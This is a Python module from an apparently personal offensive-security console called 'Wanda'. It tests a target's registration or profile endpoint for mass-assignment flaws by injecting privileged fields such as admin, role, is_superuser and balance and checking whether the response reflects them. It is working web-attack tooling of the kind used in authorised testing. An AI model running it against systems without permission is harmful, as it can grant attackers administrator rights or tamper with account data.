# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_mass_assign.py — NEW FILE. Mass assignment detection.
import urllib.parse
import json
import re
import time
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_mass_assign",
    "category": "web",
    "description": "Mass assignment — try adding privileged fields to registration/profile",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,          # registration endpoint or user update
    "METHOD": "POST",
    "EXTRA_FIELDS": "admin,is_admin,role,roles,is_staff,is_superuser,verified,email_verified,approved,active,balance,credits,level,access_level,permissions",
    "BASE_FIELDS": "username,email,password,name",
}
REQUIRED = ["TARGET"]


def _test_with_extra(client, url, method, base_data, extra_field, extra_value, findings):
    data = dict(base_data)
    # set all base fields to test values
    payload = {k: "wanda_test_" + k for k in data}
    payload[extra_field] = extra_value

    if method == "POST":
        r = client.post(url, json_body=payload)
    else:
        r = client.put(url, json_body=payload)

    if not r.ok:
        return False
    body = (r.body or "").lower()
    # check response for the extra field with our value
    if extra_field.lower() in body and str(extra_value).lower() in body:
        return True
    return False


def run(options, findings=None):
    target = options["TARGET"].strip()
    method = options.get("METHOD", "POST").upper()
    extra_fields = [f.strip() for f in options.get("EXTRA_FIELDS", "").split(",") if f.strip()]
    base_fields = [f.strip() for f in options.get("BASE_FIELDS", "").split(",") if f.strip()]

    client = get_client(findings.workspace if findings else "default")
    module("MASS ASSIGNMENT")
    info(f"Target: {target}")

    base_data = {f: f"wanda_test_{f}" for f in base_fields}
    info(f"base fields: {', '.join(base_fields)}")
    info(f"testing {len(extra_fields)} extra fields")

    divider()
    # test with a couple different values per field — but keep this reasonable
    for extra in extra_fields:
        info(f"  trying: {extra}")
        try:
            if _test_with_extra(client, target, method, base_data, extra, True, findings):
                found(f"MASS ASSIGNMENT: '{extra}' = true accepted")
                if findings:
                    findings.add_vuln({
                        "type": "mass_assignment",
                        "url": target,
                        "detail": f"extra field {extra}=true reflected in response",
                    }, severity="HIGH")
                continue
            if _test_with_extra(client, target, method, base_data, extra, "admin", findings):
                found(f"MASS ASSIGNMENT: '{extra}' = admin accepted")
                if findings:
                    findings.add_vuln({
                        "type": "mass_assignment",
                        "url": target,
                        "detail": f"extra field {extra}=admin",
                    }, severity="HIGH")
        except Exception as e:
            warn(f"  {extra} error: {e}")
        time.sleep(0.2)

    divider()
    success("mass assignment check complete")
